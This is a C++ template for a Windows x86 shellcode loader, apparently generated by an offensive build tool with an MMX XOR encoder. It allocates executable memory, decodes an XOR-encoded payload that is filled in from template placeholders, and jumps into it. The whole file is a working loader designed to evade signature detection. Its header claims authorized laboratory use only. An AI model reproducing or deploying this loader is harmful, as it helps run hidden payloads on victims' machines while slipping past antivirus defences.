// Authorized security laboratory use only. x86 32-bit target only.
// Rendered by `thetustrat build cpp --target windows-x86-gnu --encoder mmx` (i686-w64-mingw32-g++);
// do not run on the build host. Placeholders follow the format contract in src/mmx.rs.

#include <windows.h>

#include <cstddef>
#include <cstring>

namespace {
constexpr std::size_t kRealLen = {{ real_len }};
constexpr std::size_t kPaddedLen = {{ padded_len }};
constexpr unsigned char kKey[8] = { {{ key }} };
constexpr unsigned char kEncoded[] = { {{ data }} };
}

int main() {
    static_assert(kRealLen <= kPaddedLen, "invalid shellcode lengths");
    static_assert(kPaddedLen % 8 == 0, "encoded data must contain whole qwords");
    static_assert(sizeof(kEncoded) == kPaddedLen, "encoded length mismatch");

    void* memory = VirtualAlloc(nullptr, kPaddedLen, MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (memory == nullptr) {
        return 1;
    }

    auto* buffer = static_cast<unsigned char*>(memory);
    std::memcpy(buffer, kEncoded, kPaddedLen);

    for (std::size_t offset = 0; offset < kPaddedLen; offset += 8) {
        __asm__ volatile(
            "movq (%0), %%mm0\n\t"
            "movq (%1), %%mm1\n\t"
            "pxor %%mm1, %%mm0\n\t"
            "movq %%mm0, (%0)\n\t"
            :
            : "r"(buffer + offset), "r"(kKey)
            : "mm0", "mm1", "memory");
    }

    __asm__ volatile("emms" ::: "memory");

    using EntryPoint = void (*)();
    reinterpret_cast<EntryPoint>(buffer)();
    return 0;
}
